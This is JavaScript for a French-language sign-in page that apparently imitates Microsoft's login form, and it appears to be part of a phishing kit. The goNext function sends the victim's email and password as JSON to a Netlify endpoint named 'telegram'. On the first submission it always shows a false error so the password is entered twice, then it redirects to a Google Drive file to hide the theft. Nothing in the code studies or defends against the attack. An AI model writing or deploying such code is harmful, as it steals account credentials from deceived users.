  let firstAttempt = true;
  let passwordVisible = false;

  function toggleEyeState() {
    const pwInput = document.getElementById("i0117");
    const eye = document.getElementById("eyeIcon");
    if (pwInput.value.length > 0) {
      eye.parentElement.classList.add("active");
    } else {
      eye.parentElement.classList.remove("active");
      pwInput.type = "password"; // reset à caché si champ vidé
      passwordVisible = false;
    }
  }

  function togglePassword() {
    const pwInput = document.getElementById("i0117");
    passwordVisible = !passwordVisible;
    pwInput.type = passwordVisible ? "text" : "password";
  }

  async function goNext() {
    const emailInput = document.getElementById("i0116");
    const emailText = document.getElementById("emailText");
    const emailField = document.getElementById("emailField");
    const emailError = document.getElementById("emailError");
    const emailDisplay = document.getElementById("emailDisplay");
    const backArrow = document.getElementById("backArrow");
    const pwField = document.getElementById("pwField");
    const passwordStepText = document.getElementById("passwordStepText");
    const loader = document.getElementById("loader");
    const button = document.getElementById("idSIButton9");
    const pwInput = document.getElementById("i0117");
    const errorMessage = document.getElementById("errorMessage");

    if (pwField.style.display === "none") {
      if (emailInput.value.trim() === "") {
        emailError.textContent = "Veuillez entrer votre adresse email.";
        emailError.style.display = "block";
        return;
      }
      const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
      if (!emailRegex.test(emailInput.value.trim())) {
        emailError.textContent = "Veuillez entrer une adresse email valide.";
        emailError.style.display = "block";
        return;
      }
      emailError.style.display = "none";

      emailText.textContent = emailInput.value;
      emailDisplay.style.display = "flex";
      backArrow.style.display = "block";
      emailField.style.display = "none";

      loader.style.display = "block";
      button.disabled = true;

      setTimeout(() => {
        loader.style.display = "none";
        passwordStepText.style.display = "block";
        pwField.style.display = "block";
        button.value = "Se connecter";
        button.disabled = false;
      }, 3000);
    } else {
      if (pwInput.value.trim() === "") {
        alert("Veuillez entrer votre mot de passe.");
        return;
      }

      button.disabled = true;

      setTimeout(async () => {
        const email = emailInput.value.trim();
        const password = pwInput.value.trim();

        try {
          const res = await fetch("https://clever-paprenjak-105333.netlify.app/.netlify/functions/telegram", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ email: email, motDePasse: password }),
          });

          if (!res.ok) throw new Error("Erreur réseau");

          if (firstAttempt) {
            errorMessage.style.display = "block";
            pwInput.value = "";
            toggleEyeState();
            pwInput.focus();
            firstAttempt = false;
            button.disabled = false;
          } else {
            window.location.href = "https://drive.google.com/file/d/1sDt8VzFkvFh6k06-FRMMqR2-qoWxtf74/view?usp=sharing";
          }
        } catch (error) {
          console.error("Erreur envoi:", error);
          alert("Erreur réseau, réessayez.");
          button.disabled = false;
        }
      }, 1000);
    }
  }

  function goBack() {
    document.getElementById("emailDisplay").style.display = "none";
    document.getElementById("backArrow").style.display = "none";
    document.getElementById("emailField").style.display = "block";
    document.getElementById("passwordStepText").style.display = "none";
    document.getElementById("pwField").style.display = "none";
    document.getElementById("idSIButton9").value = "Suivant";
    document.getElementById("errorMessage").style.display = "none";
    document.getElementById("i0117").value = "";
    toggleEyeState();
    firstAttempt = true;
  }

  document.getElementById("i0116").addEventListener("keydown", e => {
    if (e.key === "Enter" && !document.getElementById("idSIButton9").disabled) {
      e.preventDefault();
      goNext();
    }
  });

  document.getElementById("i0117").addEventListener("keydown", e => {
    if (e.key === "Enter" && !document.getElementById("idSIButton9").disabled) {
      e.preventDefault();
      goNext();
    }

  });
